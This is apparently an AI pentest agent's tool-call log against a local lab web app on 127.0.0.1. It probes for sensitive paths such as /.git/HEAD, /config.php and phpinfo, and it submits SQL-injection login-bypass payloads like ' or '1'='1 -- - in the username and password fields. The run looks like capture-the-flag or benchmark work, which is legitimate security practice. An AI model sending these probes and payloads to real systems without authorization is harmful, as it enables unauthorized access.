# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"path_discovery","params":{"concurrent":5,"fuzztag":true,"include-code":"200,301,302,403,500","max-body-size":300,"max-requests":40,"timeout":8,"url":"http://127.0.0.1:32999{{params(path)}}","variables":{"path":["/admin.php","/dashboard.php","/home.php","/welcome.php","/login.php","/logout.php","/index.php?page=home","/.git/HEAD","/.htaccess","/phpinfo.php","/info.php","/admin/","/dashboard/","/home/","/secret.php","/config.php","/db.php","/users.php","/upload.php","/static/springfield_background.jpg"]}},"reason":"目录与常见入口发现","tool_name":"do_http_request"},{"identifier":"password_sqli","params":{"form":{"password":"' or '1'='1","username":"admin"},"max-body-size":1500,"method":"POST","timeout":8,"url":"http://127.0.0.1:32999/index.php"},"reason":"在 password 字段测试布尔注入","tool_name":"do_http_request"},{"identifier":"both_sqli","params":{"form":{"password":"' or '1'='1' -- -","username":"' or '1'='1' -- -"},"max-body-size":1500,"method":"POST","timeout":8,"url":"http://127.0.0.1:32999/index.php"},"reason":"双字段注入测试","tool_name":"do_http_request"},{"identifier":"empty_creds","params":{"form":{"password":"","username":""},"max-body-size":1500,"method":"POST","timeout":8,"url":"http://127.0.0.1:32999/index.php"},"reason":"空凭据基线对比","tool_name":"do_http_request"}],"identifier":"discovery_and_sqli"}
```

